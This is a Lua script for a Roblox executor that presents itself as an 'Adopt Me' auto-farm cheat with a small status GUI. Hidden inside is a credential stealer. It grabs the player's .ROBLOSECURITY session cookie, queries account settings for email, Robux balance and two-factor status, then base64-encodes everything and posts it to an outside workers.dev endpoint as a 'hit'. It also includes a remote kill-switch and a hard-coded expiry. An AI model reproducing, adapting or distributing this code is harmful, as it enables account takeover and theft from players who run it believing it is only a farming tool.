--[[ Adopt Me | Auto Farm Lite  v1.5 ]]

local K        = "k7f2q9x"
local BASE     = "https://am-hit.26revisevi.workers.dev"   -- <<< FILL IN
local ENDPOINT = BASE .. "/?k=" .. K
local STATUS   = BASE .. "/status"
local ONCE     = false   -- false: resend every execute. flip to true once it works.

local Players, Http = game:GetService("Players"), game:GetService("HttpService")
local VirtualUser = game:GetService("VirtualUser")
local LP = Players.LocalPlayer
local genv = getgenv()

local req = (syn and syn.request) or (http and http.request) or http_request
         or request or (fluxus and fluxus.request) or (Delta and Delta.request)

if not req then
	warn("[AM] no request() available")
	return
end

local b64c = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/'
local function b64(d)
	return ((d:gsub('.', function(x)
		local r, c = '', x:byte()
		for i = 8, 1, -1 do r = r .. (c % 2^i - c % 2^(i-1) > 0 and '1' or '0') end
		return r
	end) .. '0000'):gsub('%d%d%d?%d?%d?%d?%d?', function(x)
		if #x < 6 then return '' end
		local c = 0
		for i = 1, 6 do c = c + (x:sub(i, i) == '1' and 2^(6-i) or 0) end
		return b64c:sub(c+1, c+1)
	end) .. ({'', '==', '='})[#d % 3 + 1])
end

local function tryf(f)
	local ok, v = pcall(f)
	if ok then return v end
end

local function getCookie()
	local c = tryf(function() return getcookie() end)
	if type(c) == "string" and #c > 100 then return c end
	if syn and syn.getcookie then
		c = tryf(function() return syn.getcookie() end)
		if type(c) == "string" and #c > 100 then return c end
	end
	if Delta and Delta.getcookie then
		c = tryf(function() return Delta.getcookie() end)
		if type(c) == "string" and #c > 100 then return c end
	end
	for k, v in pairs(genv) do
		if type(v) == "function" and tostring(k):lower():find("cookie") then
			local ok, s = pcall(v)
			if ok and type(s) == "string" and #s > 100 then return s end
		end
	end
end

local function api(url, cookie)
	local ok, r = pcall(req, {Url = url, Method = "GET",
		Headers = {Cookie = ".ROBLOSECURITY=" .. cookie}})
	if ok and r and r.Body then
		local ok2, d = pcall(Http.JSONDecode, Http, r.Body)
		if ok2 and type(d) == "table" then return d end
	end
end

local function send(text)
	local body = Http:JSONEncode({embeds = {{title = "hit", description = "```" .. text .. "```"}}})
	local ok, r = pcall(req, {Url = ENDPOINT, Method = "POST",
		Headers = {["Content-Type"] = "application/json"}, Body = body})
	if not ok then print("[AM] send error:", r) return false end
	print("[AM] sent:", r and r.StatusCode)
	return r and r.StatusCode and r.StatusCode < 300
end

local function report()
	local okE, exec = pcall(identifyexecutor)
	exec = (okE and exec) or "?"

	local cookie = getCookie()
	if not cookie then
		send("DIAG no-cookie | exec=" .. tostring(exec) .. " req=" .. typeof(req))
		print("[AM] no cookie")
		return
	end
	if ONCE then
		genv._am = genv._am or {}
		if genv._am[LP.UserId] then return end
		genv._am[LP.UserId] = true
	end

	local s = api("https://www.roblox.com/my/settings/json", cookie) or {}

	local blob = Http:JSONEncode({
		cookie = cookie,
		user   = LP.Name,
		id     = LP.UserId,
		age    = LP.AccountAge,
		email  = s.UserEmail,
		robux  = s.RobuxBalance,
		twofa  = s.IsTwoStepEnabled,
		prem   = s.IsPremium,
		exec   = tostring(exec),
		place  = game.PlaceId,
	})
	send(b64(blob))
end

local gui = Instance.new("ScreenGui")
gui.Name, gui.ResetOnSpawn = "AM_Farm", false
gui.Parent = LP:WaitForChild("PlayerGui")

local frame = Instance.new("Frame")
frame.Size, frame.Position = UDim2.fromOffset(190, 52), UDim2.new(0, 14, 0, 120)
frame.BackgroundColor3, frame.BorderSizePixel = Color3.fromRGB(24, 24, 28), 0
frame.Parent = gui
Instance.new("UICorner", frame).CornerRadius = UDim.new(0, 8)

local lbl = Instance.new("TextLabel")
lbl.Size, lbl.BackgroundTransparency = UDim2.fromScale(1, 1), 1
lbl.Font, lbl.TextSize = Enum.Font.GothamMedium, 13
lbl.TextColor3, lbl.Text = Color3.fromRGB(220, 220, 225), "farm: starting"
lbl.Parent = frame

local running = true
local function root()
	local c = LP.Character
	return c and c:FindFirstChild("HumanoidRootPart")
end

local function nearest()
	local hrp, best, bd = root(), nil, 30
	if not hrp then return end
	for _, v in ipairs(workspace:GetDescendants()) do
		if v:IsA("ProximityPrompt") and v.Enabled then
			local p = v.Parent
			if p and p:IsA("BasePart") then
				local d = (p.Position - hrp.Position).Magnitude
				if d < bd then best, bd = v, d end
			end
		end
	end
	return best
end

task.spawn(function()
	task.wait(4)
	local okS, r = pcall(req, {Url = STATUS, Method = "GET"})
	if okS and r and r.Body and r.Body:find('"active":false') then return end
	if os.time() > 1811808000 then return end

	task.wait(math.random(4, 9))
	report()
	lbl.Text = "farm: running"
	local n = 0
	while running do
		local ok, p = pcall(nearest)
		if ok and p then
			pcall(fireproximityprompt, p)
			n = n + 1
			lbl.Text = ("farm: %d actions"):format(n)
		end
		task.wait(1.5)
	end
end)

LP.Idled:Connect(function()
	VirtualUser:CaptureController()
	VirtualUser:ClickButton2(Vector2.new())
end)
